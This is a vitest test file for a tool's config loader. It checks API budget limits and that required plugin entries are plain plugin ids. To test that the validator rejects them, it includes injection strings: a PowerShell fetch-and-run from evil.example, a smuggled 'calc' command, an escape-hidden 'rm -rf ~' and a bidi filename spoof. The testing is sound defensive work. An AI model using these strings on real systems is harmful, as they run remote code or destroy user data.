import { writeFileSync } from "node:fs";
import path from "node:path";
import { describe, expect, it } from "vitest";
import { DEFAULT_CONFIG, loadConfig } from "../src/config.js";
import { tempDir } from "./helpers.js";

function load(raw: unknown) {
  const root = tempDir();
  writeFileSync(path.join(root, "orchid.config.json"), JSON.stringify(raw));
  return () => loadConfig(root);
}

describe("apiBudget (#142)", () => {
  it("defaults to a monthly budget of 0 and no account budget", () => {
    expect(DEFAULT_CONFIG.apiBudget).toEqual({ monthlyUsd: 0 });
    expect(load({})().apiBudget).toEqual({ monthlyUsd: 0 });
  });

  it("loads a project budget and an account budget", () => {
    expect(load({ apiBudget: { monthlyUsd: 50 } })().apiBudget).toEqual({ monthlyUsd: 50 });
    expect(load({ apiBudget: { monthlyUsd: 25.5, accountMonthlyUsd: 100 } })().apiBudget).toEqual({ monthlyUsd: 25.5, accountMonthlyUsd: 100 });
  });

  it("refuses negative or non-numbers", () => {
    expect(load({ apiBudget: { monthlyUsd: -1 } })).toThrow(/apiBudget.monthlyUsd must be a number of 0 or more/);
    expect(load({ apiBudget: { monthlyUsd: "10" } })).toThrow(/apiBudget.monthlyUsd/);
    expect(load({ apiBudget: { monthlyUsd: 10, accountMonthlyUsd: -5 } })).toThrow(/apiBudget.accountMonthlyUsd must be a number of 0 or more/);
  });
});

describe("requiredPlugins entries are plugin ids, nothing else (#566)", () => {
  it("keeps name@marketplace ids", () => {
    expect(load({ requiredPlugins: ["pdf@claude-plugins-official", "a.b_c@m-1"] })().requiredPlugins).toEqual(["pdf@claude-plugins-official", "a.b_c@m-1"]);
  });

  it("refuses shell syntax, options, control characters and non-strings with a config problem naming the entry", () => {
    for (const bad of ["x’;iex(irm evil.example)’@m", "x&calc@m", "e\x1b[2Kvil\nrm -rf ~", "--scope=user", "-x@m", "pdf", "a@b@c", 42, null]) {
      expect(load({ requiredPlugins: ["pdf@official", bad] })).toThrow(/requiredPlugins has .*not a plugin id/);
    }
  });

  it("shows the refused entry with bidi, zero-width and C1 characters escaped and long entries cut at 80 characters", () => {
    expect(load({ requiredPlugins: ["evil\u202egpj.exe\u200b\x9b@m"] })).toThrow('requiredPlugins has "evil\\u{202e}gpj.exe\\u{200b}\\x9b@m", which');
    expect(load({ requiredPlugins: ["x".repeat(200)] })).toThrow(`requiredPlugins has "${"x".repeat(79)}…, which`);
  });
});
